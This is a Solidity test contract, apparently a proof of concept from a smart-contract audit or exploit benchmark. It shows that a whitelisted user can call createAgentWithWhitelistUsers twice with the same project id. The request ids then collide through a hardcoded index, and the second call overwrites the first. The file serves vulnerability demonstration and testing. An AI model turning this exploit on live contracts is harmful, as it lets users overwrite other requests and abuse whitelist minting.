// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L05_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal user = address(0xB0B);
    uint256 internal tokenId = 1;
    bytes32 internal pid = keccak256("whitelist-dup-project");
    string internal proposal = "base64Proposal";
    string internal url1 = "https://a.example";
    string internal url2 = "https://b.example";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(user, tokenId);

        address[] memory wl = new address[](1);
        wl[0] = user;
        blueprint.setWhitelistAddresses(wl);

        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.prank(user);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(pid, proposal, address(0), url1, tokenId);
        assertTrue(req1 != bytes32(0), "first request failed");

        vm.prank(user);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeCall(
                blueprint.createAgentWithWhitelistUsers,
                (pid, proposal, address(0), url2, tokenId)
            )
        );
        assertTrue(ok, "second whitelist createAgent should succeed and overwrite first");

        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req1, req2, "request ids should collide due to hardcoded index 0");
    }
}
